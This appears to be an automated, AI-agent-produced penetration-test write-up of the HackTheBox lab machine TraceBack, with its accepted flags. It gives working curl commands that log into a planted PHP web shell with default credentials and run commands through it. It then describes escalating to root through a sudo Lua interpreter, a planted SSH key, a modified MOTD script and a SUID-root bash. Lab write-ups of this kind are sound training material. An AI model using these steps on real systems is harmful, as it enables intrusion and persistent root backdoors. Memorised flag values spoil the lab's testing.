# TraceBack (HTB machine 233)

- **Difficulty** 44 (Easy), Linux
- **Started** 2026-11-27T12:10:53Z, IP `10.129.138.106`
- **ArTeX task** 130
- **User flag** `fd52c38738c06b84ffd85ce2b36a77f5` — accepted
- **Root flag** `032f35904c51fee7813dba0093b8018c` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 69 blobs referencing `10.129.138.106`.
- ArTeX task `130`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **high** — Internet-exposed SmEvK v3 PHP web shell at http://10.129.138.106/smevk.php with default credentials admin:admin provides unauthenticated OS command execution … (finding #260, `webshell-default-credentials-rce`)
  - **high** — From webadmin, sudo -u sysadmin /home/sysadmin/luvit (NOPASSWD) executes arbitrary Lua and yields sysadmin; /etc/update-motd.d/00-header is group-sysadmin … (finding #261, `privilege-escalation-sudo-luvit-writable-motd`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.138.106 (asset ids 1809/1811/1813), Apache/2.4.29 (Ubuntu), PHP 7.2.19-0ubuntu0.18.04.2, hostname traceback. (finding #260)
- Interface: http://10.129.138.106/smevk.php (TCP/80, document root /var/www/html/). (finding #260)
- Parameters abused: uname, pass (login); a=Console, ajax=true, p1 (command execution). Session is carried by the PHPSESSID cookie set by the login response. (finding #260)
- Software: SmEvK_PaThAn Shell v3 ("coded by Kashif Khan"). Version string is exact; whether the file is a deliberately planted backdoor or an operator-installed management shell on this box was not determined. (finding #260)
- Related but distinct defect: privilege escalation from webadmin via sudo luvit + writable 00-header — reported separately as finding #261 (node 1670), referenced, not merged here. (finding #260)
- Host: traceback / 10.129.138.106 (Linux, /etc/update-motd.d dated Apr 2021, OpenSSH on 22, SmEvK web shell on 80). (finding #261)
- Sudo policy for user webadmin: (sysadmin) NOPASSWD: <redacted> — arbitrary Lua execution as sysadmin. (finding #261)
- /etc/update-motd.d/00-header (and the four sibling scripts) — mode 0775, group sysadmin, executed as root by pam_motd via sshd at login. (finding #261)
- Accounts: webadmin (uid 1000), sysadmin (uid 1001), root. (finding #261)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #260 (high, `webshell-default-credentials-rce`) — Internet-exposed SmEvK v3 PHP web shell at http://10.129.138.106/smevk.php with default credentials admin:admin provides unauthenticated OS command execution as webadmin, used to …**
- **Attack path:** The web root of 10.129.138.106 hosts a full-featured PHP web shell, SmEvK v3 (/smevk.php). It accepts the vendor-default credentials admin:admin, after which its "Console" module executes arbitrary OS commands on the host and returns stdout in the HTTP response. The result is remote command execution as webadmin (uid 1000) over plain HTTP on port 80 — no exploit, only a login form with factory credentials.
- **Reproduction / commands:** (1) Confirm the shell's login page is public and identifies itself: curl -s -i --noproxy '*' http://10.129.138.106/smevk.php → HTTP/1.1 200 OK, Set-Cookie: <redacted> body contains <title>SmEvK v3</title> and a username/password form. (2) Authenticate with the default pair and keep the session cookie: <redacted> -s -i --noproxy '*' -c coo.txt -d "uname=admin&pass=<redacted>" http://10.129.138.106/smevk.php → 200 with a new PHPSESSID and the shell UI ("SmEvK_PaThAn Shell v3 coded by Kashif Khan", menus … (3) Execute a command through the Console module using the saved cookie: <redacted> -s --noproxy '*' -b coo.txt --data-urlencode "a=Console" --data-urlencode "ajax=true" --data-urlencode "p1=id" http://10.129.138.106/smevk.php → JavaScript fragment … (4) (Chain to the flag, for completeness) run sudo -n -l in the same console → (sysadmin) NOPASSWD: <redacted>, then execute Lua as sysadmin to read /home/sysadmin/user.txt (see PoC and finding #261).

**Finding #261 (high, `privilege-escalation-sudo-luvit-writable-motd`) — From webadmin, sudo -u sysadmin /home/sysadmin/luvit (NOPASSWD) executes arbitrary Lua and yields sysadmin; /etc/update-motd.d/00-header is group-sysadmin writable and runs as …**
- **Attack path:** On the HTB host traceback (10.129.138.106), the webadmin account may run /home/sysadmin/luvit as sysadmin without a password and without argument restrictions; luvit is a Lua interpreter, so any attacker-controlled .lua file is executed as sysadmin. Because /etc/update-motd.d/00-header is group-writable by sysadmin (mode 0775 root:<redacted>) and is executed by pam_motd as root on every SSH login, a webadmin → sysadmin → root chain follows in two steps, ending with /root/root.txt, a SUID-root bash, and full root code execution.
- **Reproduction / commands:** (1) Enumerate sudo and the motd directory: sudo -n -l; ls -la /etc/update-motd.d/; ls -la /home/sysadmin/ Confirm the (sysadmin) NOPASSWD: <redacted> rule and -rwxrwxr-x 1 root sysadmin ... 00-header. (2) Confirm the Lua interpreter executes os commands as sysadmin (/tmp/p.lua): local h=io.popen("id; ls -la /home/sysadmin/; cat /home/sysadmin/user.txt") print(h:read("*a")) sudo -n -u sysadmin /home/sysadmin/luvit /tmp/p.lua → uid=1001(sysadmin) and user.txt = <hex … (3) Plant an SSH key and a root-executed MOTD payload (/tmp/p2.lua), then run it with sudo -n -u sysadmin /home/sysadmin/luvit /tmp/p2.lua: (4) Log in over SSH as sysadmin using the planted key (paramiko; no ssh binary in the container). During the login pam_motd runs the modified 00-header as root, which copies /root/root.txt to /tmp/root.txt (0644) and drops a SUID-root bash at /tmp/.rb.

### Privilege escalation

- **Finding #260 (high) — Internet-exposed SmEvK v3 PHP web shell at http://10.129.138.106/smevk.php with default credentials admin:admin provides unauthenticated OS command …:** The web root of 10.129.138.106 hosts a full-featured PHP web shell, SmEvK v3 (/smevk.php). It accepts the vendor-default credentials admin:admin, after which its "Console" module executes arbitrary OS commands on the host and returns stdout in the HTTP response. The result is remote command execution as webadmin (uid 1000) over plain HTTP on port 80 — no exploit, only a login form with factory credentials.
- **Finding #261 (high) — From webadmin, sudo -u sysadmin /home/sysadmin/luvit (NOPASSWD) executes arbitrary Lua and yields sysadmin; /etc/update-motd.d/00-header is …:** On the HTB host traceback (10.129.138.106), the webadmin account may run /home/sysadmin/luvit as sysadmin without a password and without argument restrictions; luvit is a Lua interpreter, so any attacker-controlled .lua file is executed as sysadmin. Because /etc/update-motd.d/00-header is group-writable by sysadmin (mode 0775 root:<redacted>) and is executed by pam_motd as root on every SSH login, a webadmin → sysadmin → root chain follows in two steps, ending with …

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 233).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=130` has status `done`, completed `2026-11-27T12:15:26.24219+00:00`.
- Findings recorded for this task: 2 (finding IDs #260, #261).
- Measured impact recorded in finding reports: #260: 1 of 1 tested credential pair worked (admin:admin). No other pair was tried, so the ratio is exact but the sample is one. 1 of 1 command-execution channels tested returned live output: POST a=Console&ajax=true&p1=<cmd> with a valid PHPSESSID echoed uid=1000(webadmin) … | #261: Executed live against the target: sudo -n -l as webadmin returned exactly 1 usable sudo rule: (sysadmin) NOPASSWD: <redacted> — 1 of 1 audited rules is trivially weaponisable (no command/argument whitelist). 5 of 5 scripts in /etc/update-motd.d/ (00-header, 10-help-text …

### Source references

- Queue entry: `notes/queue.json` (id 233, slug `traceback-233`, state `solved`, retired `true`).
- Task record: `data/tasks/130/` (11 files; task name `HTB TraceBack (10.129.138.106)`).
- Local ARTEX task DB findings: #260, #261.
- Captured transcripts: `data/transcripts/conv-261.jsonl`, `data/transcripts/conv-262.jsonl`, `data/transcripts/exp130-planner.jsonl`, `data/transcripts/exp130-worker-i1665.jsonl`, `data/transcripts/exp130-worker-i1671.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 69 blobs referencing `10.129.138.106`.
- Historical ARTEX run log: `.work/logs/box-233.log` (main checkout).
